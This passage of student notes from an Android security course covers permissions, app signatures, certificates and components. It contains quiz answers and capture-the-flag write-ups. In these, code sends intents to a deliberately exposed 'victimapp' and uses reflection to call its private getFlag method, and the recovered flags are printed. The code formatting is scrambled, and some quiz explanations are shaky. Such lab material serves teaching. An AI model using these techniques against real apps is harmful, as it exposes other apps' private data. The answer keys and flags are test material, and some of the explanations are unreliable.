More on group/permission mappings here.

Seeing *permissions from* *an app perspective*, they are written inside the Manifest file, parsed in the installation of the application and the permissions.

The following is an example of permission request:

![Image on page 28, not described yet](images/b5505290f786.webp)

These are handled as Linux groups:

- INTERNET permission → app's user is added to "inet" Linux group
- BLUETOOTH permission → app's user is added to "bt\_net" Linux group
- Declaration in AOSP (Android Open-Source Project): code here

Apps can also define custom permissions (documentation here), like:

![Image on page 28, not described yet](images/51fc246aa54a.webp)

- “System” permissions are defined the same way
- Inside AndroidManifest.xml (AOSP reference code here)
- By default, android:exported is false
- BUT if the component defines an “intent filter”, the default value is “true”.

Apps' components can specify which permissions are required to use them:

![Image on page 28, not described yet](images/79a9f2bf305f.webp)

There can be custom permission use cases:

```
-  protectionLevel = "signature"
```

- Only apps signed by the same developer / company can get it
- Example: big company with many apps
- Facebook wants all its apps to have access to users' posts
- Facebook does not want any other app to have access to this information

```
-  protectionLevel = "dangerous"
```

- App controls security-related things / information (which are not strictly related to Android)
- App wants to provide this capability to other apps, but it wants to warn the user first

#### 5.1 QUESTIONNAIRE 2 – LECTURE 3

1) Two apps can have a sharedUserID if:

a. they share the same signature b. they share the same AndroidManifest file c. they share the same package name and the same signature

The package name it’s the unique identifier of the app and it’s unique; we can have different apps sharing the same signature (by the same dev). We can have apps having the same group of permissions and the components must be different (package name and activity) from each other.

2) Why do we need a separation between user space and kernel space?

a. because apps can contain malicious code and might complete malicious actions if given access to the kernel space b. because apps are sandboxed c. because this is how Linux works

Thinking about vertical and horizontal separation of user apps between spaces.

3) The binder kernel driver allows an app to:

a. be executed and interact with other apps b. be executed c. be executed, interact with other apps and access to shared resources

The binder allows apps to be executed (even showing a simple activity), because they are shared resources.

4) Normal permissions:

a. are automatically granted without the user involvement b. are automatically granted with a notification to inform the user c. are granted at runtime

These permissions are hidden for the user, only the dangerous ones are shown.

5) Signature permissions are granted to:

a. system apps b. apps signed with the platform keys c. apps signed with the same signature as the app defining the permission

Each app has its own signature but having the same one basically gives access to the same files, set of custom permissions, etc. The whole list of usual permissions does not require a signature, then system permissions, which do require a signature, e.g. by the manufacturer.

6) A component declared in the manifest file a. in older Android versions, is exported by default if it also declares an intent filter b. is exported by default if it is an activity c. is exported by default

The activity is exported by default if it is the MainActivity, but you are not required to export an intent, only if you want to export it to other apps.

7) In Android, what is the relationship between app permissions and GIDs (Group IDs)?

a. Android app permissions and GIDs are unrelated; they serve different security purposes within the Android ecosystem. b. Each Android permission corresponds to a unique GID, allowing apps with specific permissions to access resources and services within their associated GID. c. Android app permissions are associated with various system-defined GIDs, granting apps access to resources and services based on their assigned GID.

A GID maps with a group of permissions and inside of it we can map uniquely IDs depending on the specific context (say, a GID and a set of sub-GIDs). For example, if I have a GID 1 referred say for contacts, giving the 1 GID, maps the contacts; via sub-GIDs, we map other permissions each time.

#### 5.2 CHALLENGE 2 – JUSTASK

Challenge description:

*There is an app installed on the system. The app has four activities. Each of them has one part of the flag. If* *you ask them nicely, they will all kindly reply with their part of the flag. They will reply with an Intent, the* *part of the flag is somehow contained there. Check the app's manifest for the specs. Good luck ;-)* *\<?xml version="1.0" encoding="utf-8"?\>* *\<manifest xmlns:android="http://schemas.android.com/apk/res/android"* *package="com.example.victimapp"\>* *\<application* *android:allowBackup="true"* *android:icon="@mipmap/ic\_launcher"* *android:label="@string/app\_name"* *android:roundIcon="@mipmap/ic\_launcher\_round"* *android:supportsRtl="true"* *android:theme="@style/Theme.VictimApp"\>* *\<activity android:name=".MainActivity"\>* *\<intent-filter\>* *\<action android:name="android.intent.action.MAIN" /\>* *\<category android:name="android.intent.category.LAUNCHER" /\>* *\</intent-filter\>* *\</activity\>* *\<activity android:name=".PartOne" android:exported="true"/\>* *\<activity android:name=".PartTwo"\>* *\<intent-filter\>* *\<action android:name="com.example.victimapp.intent.action.JUSTASK"/\>* *\<category android:name="android.intent.category.DEFAULT"/\>* *\</intent-filter\>* *\</activity\>* *\<activity android:name=".PartThree" android:exported="true"/\>* *\<activity android:name=".PartFour"\>* *\<intent-filter\>* *\<action android:name="com.example.victimapp.intent.action.JUSTASKBUTNOTSOSIMPLE"/\>* *\<category android:name="android.intent.category.DEFAULT"/\>* *\</intent-filter\>* *\</activity\>* *\</application\>* *\</manifest\>*

Solution

Basically, it’s all specified inside the Manifest file. We have four Intents to launch and we’re gonna do that as components. We don’t need any other class other than the MainActivity one. Inside of it, we’re gonna declare each Intent locally, create it as part of the package “com.example.victimapp” and the part specified each time.

For this, we can simply use (Kotlin like), the startActivityForResult method, giving each time the Intent order code and the intent themselves.

So we will have something like:

```
class MainActivity : ComponentActivity() {
```

private val TAG = "MOBIOTSEC" private val PART\_ONE = 1 private val PART\_TWO = 2 private val PART\_THREE = 3 private val PART\_FOUR = 4

```
    private val flag = arrayOfNulls<String>(4)
```

private var counter = 0

```
    override fun onCreate(savedInstanceState: Bundle?) {
```

super.onCreate(savedInstanceState)

Log.i(TAG, "Entered main")

```
        try {
            // PartOne
```

val intentPartOne = Intent() intentPartOne.*component* = ComponentName("com.example.victimapp", "com.example.victimapp.PartOne") startActivityForResult(intentPartOne, PART\_ONE)

Log.i(TAG, "Sent Part \$PART\_ONE")

```
            // PartTwo
```

val intentPartTwo = Intent("com.example.victimapp.intent.action.JUSTASK") startActivityForResult(intentPartTwo, PART\_TWO)

Log.i(TAG, "Sent Part \$PART\_TWO")

```
            // PartThree
```

val intentPartThree = Intent() intentPartThree.*component* = ComponentName("com.example.victimapp", "com.example.victimapp.PartThree") startActivityForResult(intentPartThree, PART\_THREE)

Log.i(TAG, "Sent Part \$PART\_THREE")

```
            // PartFour
```

val intentPartFour = Intent("com.example.victimapp.intent.action.JUSTASKBUTNOTSOSIMPLE") startActivityForResult(intentPartFour, PART\_FOUR)

Log.i(TAG, "Sent Part \$PART\_FOUR")

```
        } catch (ex: Exception) {
```

Log.e(TAG, ex.toString())

Each time, then, according to the Intent order, we’re gonna decrypt the single Intent files and decrypt the whole flag. Making some debugs, we see that we receive strings from the Intents, but the fourth one is at least 220 bytes long; in the solution, then, I created the onActivityResult to have a subroutine that recursively checks the flag part and decrypts the whole data arriving in reverse, from the fourth up to the first one.

```
override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
```

super.onActivityResult(requestCode, resultCode, data)

Log.i(TAG, "Got data from Part \$requestCode")

```
    if (data != null) {
```

val flagPart = decryptBundle(data) flag\[requestCode - 1\] = flagPart counter++

Log.i(TAG, "Received Part \$requestCode:\\n\$flagPart")

```
        if (counter == 4) {
```

val completeFlag = flag.*joinToString*("")

Log.i(TAG, "Complete Flag:\\n\$completeFlag")

```
        }
    } else {
```

Log.e(TAG, "Received null data from Part \$requestCode")

We then map a key for each Bundle we get, recursively taking the values and appending them; we do know the initial part of the flag, so we simply map iteratively and continuing unless we hit the final bytes, so the string will be fully decrypted in reverse. In the end, we will just need to reorder the pieces.

```
private fun decryptBundle(intent: Intent): String {
```

val flagPart = StringBuilder()

```
    fun extractFlagFromBundle(bundle: Bundle) {
        for (key in bundle.keySet()) {
```

val value = bundle.get(key)

```
            if (value is Bundle) {
```

extractFlagFromBundle(value) // Recursively extract from nested Bundles

```
            } else {
```

flagPart.append("\$key: \$value\\n")

```
                if (key == "flag" && flagPart.contains("FLAG{")) {
                    // Stop if we found the complete flag
                    return
        }
    }
```

val extras = intent.*extras*

```
    if (extras != null) {
```

extractFlagFromBundle(extras)

```
    }
    return flagPart.toString()
}
```

This is a sample of execution of above code:

```
Starting: Intent { cmp=com.example.justask/.MainActivity }
--------- beginning of main
10-12 19:06:48.453 27448 27448 I MOBIOTSEC: Entered main
10-12 19:06:48.463 27448 27448 I MOBIOTSEC: Sent Part 1
10-12 19:06:48.467 27448 27448 I MOBIOTSEC: Sent Part 2
10-12 19:06:48.471 27448 27448 I MOBIOTSEC: Sent Part 3
10-12 19:06:48.478 27448 27448 I MOBIOTSEC: Sent Part 4
10-12 19:06:48.914 27448 27448 I MOBIOTSEC: Got data from Part 4
10-12 19:06:48.914 27448 27448 I MOBIOTSEC: Received Part 4:
10-12 19:06:48.914 27448 27448 I MOBIOTSEC: never ending story: _cadendo}
10-12 19:06:48.914 27448 27448 I MOBIOTSEC: Got data from Part 3
10-12 19:06:48.916 27448 27448 I MOBIOTSEC: Received Part 3:
10-12 19:06:48.916 27448 27448 I MOBIOTSEC: hiddenFlag: _sed_saepe
10-12 19:06:48.916 27448 27448 I MOBIOTSEC: flag: let's spice this up
10-12 19:06:48.916 27448 27448 I MOBIOTSEC: Got data from Part 2
10-12 19:06:48.916 27448 27448 I MOBIOTSEC: Received Part 2:
10-12 19:06:48.916 27448 27448 I MOBIOTSEC: flag: lapidem_non_vi
10-12 19:06:48.916 27448 27448 I MOBIOTSEC: Got data from Part 1
10-12 19:06:48.917 27448 27448 I MOBIOTSEC: Received Part 1:
10-12 19:06:48.917 27448 27448 I MOBIOTSEC: flag: FLAG{Gutta_cavat_
10-12 19:06:48.932 27448 27448 I MOBIOTSEC: Complete Flag:
10-12 19:06:48.932 27448 27448 I MOBIOTSEC: flag: FLAG{Gutta_cavat_
10-12 19:06:48.932 27448 27448 I MOBIOTSEC: flag: lapidem_non_vi
10-12 19:06:48.932 27448 27448 I MOBIOTSEC: hiddenFlag: _sed_saepe
10-12 19:06:48.932 27448 27448 I MOBIOTSEC: flag: let's spice this up
10-12 19:06:48.932 27448 27448 I MOBIOTSEC: never ending story: _cadendo}
```

The flag is made of these ones:

```
FLAG{Gutta_cavat_ (1)
lapidem_non_vi (2)
_sed_saepe (3)
_cadendo} (4)
```

Recostructing it in order:

```
> `FLAG{Gutta_cavat_lapidem_non_vi_sed_saepe_cadendo}`
```

### 6 APP SIGNATURES AND CERTIFICATES (LECTURE 4)

Inside apps, signatures come as certificates:

- They are documents composed by the public key of a *public/private key pair*
- They are also made with some metadata identifying the owner of the key (person, company, or something else)
- The owner of the certificate holds the corresponding private key

What basically happens is this cycle:

- Developer generates a public/private key pair
- Private key: PRIV
- Public key: PUB
- The developer keeps PRIV secret
- PUB, as the name suggests, is public

A digital certificate is an electronic document that is used to identify an individual, a server, a company, or some other entity.

- Certificates use *public key cryptography* to address the problem of *impersonation* - Files with *limited validity* used to guarantee an identity
- *Certificate authorities (CAs)* are entities that validate identities and issue certificates

There are many standards for creating certificates, the most used is *X509* (standard used in public key infrastructure (PKI) systems, digital document binding trust in chain).

- The *CA digital signature* allows the certificate to function as a *letter of introduction for users* *who know and trust the CA*, but *do not know the* *entity* that is *identified by the certificate* (to certify it wasn’t tampered).

Generally, a certificate is composed by User and CA metadata and User’s public key (to decode signature):

- Version, Serial number, Validity
- Owner public key
- Owner information
- Public key expiration time
- The CA that released the certificate
- The CA digital signature

The below schema describes how the complete workflow of the certificate-signing request works:

![Image on page 34, not described yet](images/02f4f85d079e.webp)

First, the key pair is generated and then the client sends its public key and metadata information allowing to identify the client itself.

- This forms the *Certificate Signing Request (CSR)*, formal request made by an entity (e.g., a web server or an individual) to a Certificate Authority (CA)
- This is used to generate a digital certificate only if the identity of the client is valid (also attaching metadata of itself along with the client inside the certificate)

Let’s discuss a different example, using signing and verification as discussion:

- Suppose we have a bunch of metadata that we want to transmit, guaranteeing this was not compromised during transmission and the receiver being aware of the sender identity.
- We take this data and apply an hash function, transforming an unlimited amount of data in an information of fixed length.
- We then encrypt such hash with our own private key (we don’t share this one), instead we share our public key along with the certificate to decrypt the signature
- We then try to retrieve the original data calculating the hash function from the digitally signed data and retrieve the signature data attached; if the hash on this signature matches the signature of the data, then the signature is considered valid

The entire process of signing and verifying might be summarized by this image:

![Image on page 35, not described yet](images/0cec877e09b7.webp)

The workflow in the image shows the process of signing and verifying a digital signature.

Signing

- The signer creates a hash of the data to be signed.
- The signer encrypts the hash using their private key.
- The signer attaches the signature to the data.

Verification

- The verifier decrypts the signature using the signer's public key.
- The verifier creates a hash of the data.
- The verifier compares the two hashes. If the hashes are equal, the signature is valid.

A few comments on the CA (Certification Authority):

- The CA signature guarantees the device - key bond
- There’s a public list for “valid” and “expired” certificates at any given moment
- Each CA establishes its own procedure necessary for the client to get the certification

We have two types of CA:

- the *public* ones, which are the *trusted* ones
- the *private* ones, which are the *untrusted* ones

The CA structure is hierarchical, as the right figure describes:

![Image on page 36, not described yet](images/d0c134052c35.webp)

- Root CA
- This is self signed
- Subordinate CAs
- These are signed by Root CA
- CAs under the subordinate CAs
- They have their CA certificates signed by the higher-level subordinate CAs

Hierarchically, we have a certification trust chain from the lower-level up to the root one. There are no external identities checking the validity of the CAs themselves.

Every developer can use a self-signed certificate embedded within the same application:

- This kind of certificate is issued by the

![Image on page 36, not described yet](images/f9c5949e9311.webp)

same entity it certifies

- It’s usually signed with CA’s private key
- Certificates at the roots of the CA tree are self-signed
- Trust problem: the CA can emit as many certificates as it wants
- In the web browsing (where SSL certificates are used), if a certificate is expired and not checked by any CA, you can either go away or move on with navigation

In Android we rely on the same system, but we don’t use certificates to check safety, but to distinguish between each developer (not to identify them):

- Certificates are not signed by CAs
- Apps' certificates can be self-signed
- SSL certificates can be self-signed, but they are not trusted by default
- Usually it’s data appended to the manifest file, so anyone can create some data and make it seem like this is the “official” app
- How can we distinguish such a thing?
- We use certificates for this purpose
- A use case scenario might be updating an app with a fake one, so the latter will have access to all the personal data of the app, so not good
- We just check the signatures are the same; this ensures they were developed by the same people

You can distinguish "system" vs "normal" apps:

- System apps are those that are signed with a "system" certificate
- the same as the underlying Android features
- That's how the system deals with "signature" permissions

So, you can determine that a given Facebook app has the same developer as a given Messenger app, but by only checking an app's certificate you cannot determine whether the Facebook app you have is the legitimate/official one.

In the case of SSL certificates, instead:

- The SSL certificate itself is part of a chain of trust, often referred to as the certificate chain.
- Each certificate in the chain is signed by the one above it, forming a hierarchy.
- Your browser comes pre-installed with a list of root certificates, which are certificates of trusted authorities.
- The last certificate in the chain should be signed by one of these root certificates.

The following is an example for generating a key pair and storing it in the specified keystore file with the provided configurations.

![Image on page 37, not described yet](images/a7a4adeec2ff.webp)

Instead, this one is a command to sign an APK file using the key pair stored in the specified keystore, applying the specified signature and digest algorithms.

![Image on page 37, not described yet](images/28c06631b885.webp)

If you open the certificate with a program, say *jadx*, which is a decompiler (so, it tries to retrieve the original source code of the application). In the lecture example:

![Image on page 37, not described yet](images/f54e069ec36e.webp)

One can also protect the files via the signature of the app and *jadx* will give us a warning in case they were not protected, as happens here (the source code is protected anyway):

![Image on page 37, not described yet](images/f20722b88839.webp)

#### 6.1 CHALLENGE 3 – SERIALINTENT

Challenge description:

*Start the SerialActivity, it will give you back the flag. Kinda.*

*Check out the source code of the AndroidManifest file, the SerialActivity and the FlagContainer classes of the* *victim app.* *=====================================================* *\<?xml version="1.0" encoding="utf-8"?\>* *\<manifest xmlns:android="http://schemas.android.com/apk/res/android"* *package="com.example.victimapp"\>* *\<application* *android:allowBackup="true"* *android:icon="@mipmap/ic\_launcher"* *android:label="@string/app\_name"* *android:roundIcon="@mipmap/ic\_launcher\_round"* *android:supportsRtl="true"* *android:theme="@style/Theme.VictimApp"\>* *\<activity android:name=".MainActivity"\>* *\<intent-filter\>* *\<action android:name="android.intent.action.MAIN" /\>* *\<category android:name="android.intent.category.LAUNCHER" /\>* *\</intent-filter\>* *\</activity\>* *\<activity android:name=".SerialActivity" android:exported="true"/\>* *\</application\>* *\</manifest\>* *=====================================================* *package com.example.victimapp;* *import android.app.Activity;* *import android.content.Intent;* *import android.os.Bundle;* *import android.util.Log;* *import androidx.appcompat.app.AppCompatActivity;*

```
public class SerialActivity extends AppCompatActivity {
```

*@Override*

```
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        Log.e("MOBIOTSEC", "shuffling");
        FlagShuffler fs = new FlagShuffler();
        FlagContainer fc = fs.shuffleFlag(MainActivity.flag);
        Log.e("MOBIOTSEC", "sending back intent");
        Intent resultIntent = new Intent();
```

*resultIntent.putExtra("flag", fc);* *setResult(Activity.RESULT\_OK, resultIntent);*

```
        finish();
    }
}
```

*=====================================================* *package com.example.victimapp;* *import android.util.Base64;* *import android.util.Log;* *import java.io.Serializable;* *import java.nio.charset.Charset;* *import java.util.ArrayList;*

```
public class FlagContainer implements Serializable {
    private String[] parts;
    private ArrayList<Integer> perm;
    public FlagContainer(String[] parts, ArrayList<Integer> perm) {
        this.parts = parts;
        this.perm = perm;
    }
    private String getFlag() {
        int n = parts.length;
        int i;
        String b64 = new String();
        for (i=0; i<n; i++) {
            b64 += parts[perm.get(i)];
        }
        byte[] flagBytes = Base64.decode(b64, Base64.DEFAULT);
        String flag = new String(flagBytes, Charset.defaultCharset());
        return flag;
    }
}
```

Useful docs:

- Explicit and implicit intents: https://developer.android.com/guide/components/intents-filters
- Retrieving a result from an activity: https://developer.android.com/training/basics/intents/result
- The Serializable interface: https://developer.android.com/reference/java/io/Serializable
- Java reflection: https://www.oracle.com/technical-resources/articles/java/javareflection.html (edited)

Warning

If you have this error: *3 issues were found when checking AAR metadata:*

*1. Dependency 'androidx.activity:activity:1.8.0' requires libraries and applications thatdepend on it to* *compile against version 34 or later of theAndroid APIs.:app is currently compiled against android-* *33.Recommended action: Update this project to use a newer compileSdkof at least 34, for example 34.Note* *that updating a library or application's compileSdk (whichallows newer APIs to be used) can be done* *separately from updatingtargetSdk (which opts the app in to new runtime behavior) andminSdk (which* *determines which devices the app can be installedon).*

*2. Dependency 'androidx.activity:activity-ktx:1.8.0' requires libraries and applications thatdepend on it to* *compile against version 34 or later of theAndroid APIs.:app is currently compiled against android-* *33.Recommended action: Update this project to use a newer compileSdkof at least 34, for example 34.Note* *that updating a library or application's compileSdk (whichallows newer APIs to be used) can be done* *separately from updatingtargetSdk (which opts the app in to new runtime behavior) andminSdk (which* *determines which devices the app can be installedon).*

*3. Dependency 'androidx.activity:activity-compose:1.8.0' requires libraries and applications thatdepend on* *it to compile against version 34 or later of theAndroid APIs.:app is currently compiled against android-* *33.Recommended action: Update this project to use a newer compileSdkof at least 34, for example 34.Note* *that updating a library or application's compileSdk (whichallows newer APIs to be used) can be done* *separately from updatingtargetSdk (which opts the app in to new runtime behavior) andminSdk (which* *determines which devices the app can be installed on).*

You just need to set inside *build.gradle.kts* the compileSdk to 34, sync the project and then “File \> Sync Project with Gradle Files”

Solution

First thing first, we need to properly launch the *SerialActivity* and see what output it logs: package com.example.serialintent import android.app.Activity import android.content.ComponentName import android.content.Intent import android.os.Bundle import android.util.Log import androidx.activity.ComponentActivity import androidx.activity.result.ActivityResult import androidx.activity.result.contract.ActivityResultContracts

```
class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
```

super.onCreate(savedInstanceState) val launchActivity = registerForActivityResult(ActivityResultContracts.StartActivityForResult()) **{** result: ActivityResult **-\>**

```
                if (result.resultCode == Activity.RESULT_OK) {
                    // There are no request codes
```

val data: Intent? = result.*data*

```
                    // Handle the result here
            }
```

val intent = Intent() intent.*component* = ComponentName("com.example.victimapp", "com.example.victimapp.SerialActivity") launchActivity.launch(intent)

Log.i("MOBIOTSEC", "Launched intent!")

Then the prompt will be something similar to this:

*Starting: Intent { cmp=com.example.serialintent/.MainActivity }* *--------- beginning of main* *10-17 22:00:19.083 13135 13135 I MOBIOTSEC: Launched intent!* *10-17 22:00:19.694 13207 13207 E MOBIOTSEC: shuffling* *10-17 22:00:19.694 13207 13207 E MOBIOTSEC: sending back intent*

As the challenge specifies, we need to leverage *Java Reflection*, so we need to call the getFlag function which is inside flagContainer. We don’t care about perm or other stuff, we just need to call properly the method serializing the right way, as the challenge also suggests. To do that, we use two inline functions (found online), then serialize the flag properly.

Keep in mind we need to import the FlagContainer class and replicate the folder structure (so, where there is the MainActivity, just outside create “victimapp” folder with FlagContainer.java like this):

![Image on page 41, not described yet](images/31f1215aba55.webp)

This function covers the serialization, making the getFlag method accessible and correctly reversing the flag (just invoke that method and we’re good).

```
private fun handleFlag(data: Intent?) {
    if (data != null) {
        // Extract the FlagContainer using reflection
```

Log.e("MOBIOTSEC", "Extracting flag") val flagContainer = data.*serializable*\<FlagContainer\>("flag")

```
        if (flagContainer != null) {
            try {
```

val getFlagMethod = flagContainer.*javaClass*.getDeclaredMethod("getFlag") getFlagMethod.*isAccessible* = true val flagValue = getFlagMethod.invoke(flagContainer) as String

```
                // Log the flag
```

Log.i("MOBIOTSEC", "Reversed Flag: \$flagValue")

```
            } catch (e: Exception) {
```

Log.e("MOBIOTSEC", "Error extracting flag: \${e.message}")

![Image on page 42, not described yet](images/1389d0373d58.webp)

These ones are the two inline functions as said to replace *getSerializableExtra*, which can be used instead of: val flagContainer = data.*serializable*\<FlagContainer\>("flag") inline fun \<reified T : Serializable\> Bundle.serializable(key: String): T? = when {

Build.VERSION.*SDK\_INT* \>= Build.VERSION\_CODES.*TIRAMISU* -\> getSerializable(key, T::class.*java*) else -\> @Suppress("DEPRECATION") getSerializable(key) as? T

```
    }
    inline fun <reified T : Serializable> Intent.serializable(key: String): T? = when {
```

Build.VERSION.*SDK\_INT* \>= Build.VERSION\_CODES.*TIRAMISU* -\> getSerializableExtra(key, T::class.*java*) else -\> @Suppress("DEPRECATION") getSerializableExtra(key) as? T

For the Java version the same thing as above, but: *@Override*

```
protected void onCreate(Bundle savedInstanceState){
        super.onCreate(savedInstanceState);
        Intent intent = new Intent();
```

*intent.setComponent(new ComponentName("com.example.victimapp",* *"com.example.SerialActivity");* *startAcitivityForResult.launch(intent)*

*@Override* *private ActivityResultLauncher\<Intent\> startActivityForResult =* *registerForActivityResult(Result(ActivityResultContracts.StartActivityForResult(), result -\> {*

```
        if(result.resultCode == Activity.RESULT_OK) {
                 Intent data = Intent.getData();
            }
};
// Last part for handleFlag to replace deprecated getSerializableExtra translating the Kotlin counterpart
public class SerializableUtils {
    public static <T extends Serializable> T getSerializable(Bundle bundle, String key, Class<T> clazz) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return bundle.getSerializable(key, clazz);
        } else {
            //noinspection deprecation
            return (T) bundle.getSerializable(key);
    public static <T extends Serializable> T getSerializable(Intent intent, String key, Class<T> clazz) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return intent.getSerializableExtra(key, clazz);
        } else {
            //noinspection deprecation
            return (T) intent.getSerializableExtra(key);
        }
    }
}
```

#### 6.2 QUESTIONNAIRE 3  - LECTURE 4

1) What is the main purpose of Android signatures? a. Verifying the developers' real identity b. Distinguishing between developers c. Identifying developers

2) What else can an app signature used for? a. Guaranteeing the Android permission model b. Guaranteeing the integrity of an Android app content c. Guaranteeing the Android sandbox model

So, permission models don’t matter at all, only the integrity of the app content.

3) If you try to install an app with the same package name of a different one that is already installed: a. the Android OS will check the signature of the new one and, if equal to the already installed one, it will update the latter with the former b. the Android OS will deny the installation of the new app by default c. the Android OS will check the signature of the new one and, if both apps have a sharedUserID, it will update the old with the new one

4) Which of the following is true about Android app signatures? a. Every Android app must be signed with a certificate. b. Android apps can be distributed without any signature. c. Android app signatures are optional.

5) How are Android app certificates managed in the development process? a. Developers create and manage their own certificates. b. All Android apps share a common certificate. c. Certificates are not required during development.

6) Which type of certificate is typically used for Android apps during the development? a. Release certificate b. Self-signed certificate c. Debug certificate

Release and debug certificate are both self-signed, so the right answer is the second one.

7) Why is it essential to protect the private key associated with an Android app certificate? a. To improve the app's user interface b. To ensure compatibility with older devices c. To prevent unauthorized signing of apps

8) How can you generate a self-signed certificate for Android app development? a. Generate it using the keytool or a similar tool b. Use a built-in Android system certificate c. Purchase it from Google Play Store d. Request one from a Certificate Authority (CA)

9) How can you check the certificate information of an installed Android app? a. Using the "keytool" command or a certificate viewer tool b. Through the "About" section of the app c. By looking at the app's source code

We don’t need to decompile or open the .apk file; we first disassembly the file (making it human-readable), then we decompile (going back to binary files).

### 7 ANDROID COMPONENTS (LECTURE 5)

All the components are exported via declaration inside the Manifest

![Image on page 45, not described yet](images/c9ab5c227029.webp)

file and marked explicitly as exported, otherwise it would be simply seen by the same app.

The first type of component to keep in mind are the Activities, which are the first thing a user sees on the screen and usually provide UI elements to interact with the user with the app itself.

- By default, there is a simple activity activated when the icon of the app is clicked on the launcher and this is the

*MainActivity*, immediately recognizable by its intent filter.

- The Android OS intercepts the event itself and then forwarded to the interested application to start its execution.

Their complete lifecycle is shown here on the right.

A brief summary of the lifecycle:

- The activity is created (onCreate)
- The activity is started when it is brought to the foreground (onStart)
- The activity is resumed when it gains focus (onResume)
- The activity runs in the foreground
- The activity is paused when it loses focus but is still in memory (onPause)
- It can either return active when focused (onResume)
- Otherwise, after a while, Android OS kills the process, considering other higher priority processes need memory
- The activity is stopped when it is no longer in memory (onStop)
- The activity is destroyed when it is removed from memory (onDestroy)

To start an activity:

- we can simply call startActivity (event)
- or just use intents
- they can be implicit (ask a specific action) or explicit (get a specific target component)

The new activities can also get an “answer/result”

![Image on page 45, not described yet](images/9f15b8748392.webp)

and to do so, we use a set of specific APIs (which are deprecated by now, but till usable, as you can see from previous challenges above).

In this scenario, we can invoke a component from the application A inside the application B, as you can see, inside the *onCreate* method, then specifying the result – figure here on the right.

Given, as said, this API is deprecated, you have to resort to something like this to update it accordingly.

Intents are not used for real communication between applications, but only “sending a message and getting a reply”; for the first purpose, we use Messengers.

The second type of component we’re going to analyze are the Services, which are components without graphical interface (full doc here).

To start the execution of a service:

- An intent declaration is needed inside the manifest file
- The intent must be an explicit intent
- This is made for security reasons: in the case of activities, we have no problem because there is a “chooser dialog” to handle a specific event, but for services, we have no control on what can be called)
- Usually, services are started with:

```
•  Intent i = new Intent(...)
•  startService(explicitIntent)
```

To get back a reply from Services:

- There is no analogous of startActivityForResult
- There are some ways, but the easiest one is via broadcast intents

We have three types of services:

- Background
- They perform an operation that *isn't directly noticeable* by the user
- Start with startService()

```
•  startService() → S.onCreate() → S.onStartCommand()
```

- Foreground
- They perform an *operation that is noticeable* to the user (makes visible operations)
- Start with startService() + startForeground() (from the service's onCreate)

```
•  startService() → S.onCreate() → S.onStartCommand()
```

- Bound
- They are more complex, as they follow a client-server IPC-based interaction
- connection between the calling components and the called ones
- A service is bound when an app *binds* to it by calling bindService()
- Client → service communications
- If the service needs to send back a message, the client needs to create a Messenger

```
•  bindService() → S.onCreate() → S.onBind()
```

- Possible doc here

There are three ways of implementing Services:

*1. Local Service (Intra-App)*

- Create a service within your app
- Uses the Binder but stays within the same app
- Ideal for tasks within the app, without Inter-Process Communication (IPC) overhead *2. Using a Messenger*
- Communicate between components using a message-passing mechanism
- Involves a Messenger and Handlers for message handling
- Versatile for different components but limited to message-passing

*3. Using AIDL*

- Implements client-server communication with AIDL-defined interfaces
- Supports complex data types and structured communication
- Suitable for exposing services to other apps and intricate IPC

So, to summarize:

- if you want to have something independent, just use Background/Foreground services - if you want to continuously communicate with the called component use Bound services

As said, if we start foreground/background services, we might get a reply via broadcast intents.

- In this case, the intent is sent broadcast, so every single app on the phone associated with that intent

For this, we have specific Broadcast Receivers, which are the third type of component we’re going to analyze here. They are components which react to messages sent to the system level.

- To send an intent around the system aka "broadcast"

```
•  sendBroadcast(intent)
```

- Relevant broadcast receivers will be woken up

The Broadcast Receiver registration happens:

- Via manifest file (starting registration, so-called) + intent filter
- They are declared in a dynamic way via filters at run-time, no need to declare inside manifest file (only for broadcast receivers)

![Image on page 47, not described yet](images/e69271910590.webp)

Last-but-not-least, there is the Content Provider component, which sometimes is required to *share data* *across applications*.

- This is where content providers become

![Image on page 47, not described yet](images/84763929c934.webp)

particularly useful

- The design philosophy behind that is the *sandbox* one
- user space separated from the rest for the specific current app, with its folder and data separated from the rest
- The Content Provider shares important data, such as database data or important stuff that simple intents can’t handle

Basically, they are entities to make data sources (created and dealt by the app itself) and content resolvers interact with each other. The difference between Content Resolvers is to resolve URIs linked to specific Content Providers, while these ones provide an interface to query content, retrieving data in a Cursor format, which provides random read-write access to the result set.

In Android there are also built-in Content Providers, like:

```
-  Browser
```

- Browser bookmarks, browser history

```
-  CallLog
```

- Missed calls, call details

```
-  Contacts
```

- Contact details

```
-  MediaStore
```

- Media files

```
-  Settings
```

- Device settings and preferences

We can query a specific content provider via the command:

```
➢ adb shell content query --uri content://com.android.contacts/contacts
```

We have two options to define content providers, defining the more appropriate according to the situation:

- You can create your own content provider (extending ContentProvider class) - You can add the data to an existing provider
- if there's one that controls the same type of data, and you have writing permission to it

All content providers implement a common interface for:

- Querying the provider and returning results
- Adding
- Altering
- Deleting

Keep in mind that how a content provider stores its data under the cover is up to its designer.

The data model is implemented according to the way developers want, so content providers expose their data as a *simple table* (like in a database) model:

- each row is a record, and each column is data of a particular type and meaning
- every record includes a numeric \_ID field that uniquely identifies the record within the table

This regards the output, but the input has a specific format, according to the specific type of components:

![Image on page 48, not described yet](images/cc275d9c1cfd.webp)

Here, we query a specific content provider (1), declaring the specific table we want to have access to (2) and the specific row (3) with its ID (4) – numbers based on the image from left to right. Once the URI is specified, the Content Provider can either return a Content Resolver (which allows to modify the data) or the Cursor, to list the overall data and allowing to iterate backward or forward through the result set.

A query returns a set of zero or more records and to handle what it returns:

- You can use Cursor object only to read the data
- To add, modify, or delete data, you must use a ContentResolver object

#### 7.1 CHALLENGE 4 – WHEREAREYOU

Challenge description:

*You need to declare and implement a service with an intent filter with action* *com.mobiotsec.intent.action.GIMMELOCATION. The system will find your service and it will start it with a* *startForegroundService() method (and an appropriate intent as argument). The system expects to get back* *the current location (as a Location object).*

*During the test, the system will change the current location at run-time, and it will query your service to get* *the updated location. If the expected location matches with what you reply back, the flag will be printed in* *the logs.*

*Your service should "return" the reply to the system with a broadcast intent, with a specific action and* *bundle, as in the snippet below:*

```
Location currLoc = getCurrentLocation(); // put your magic here
Intent i = new Intent();
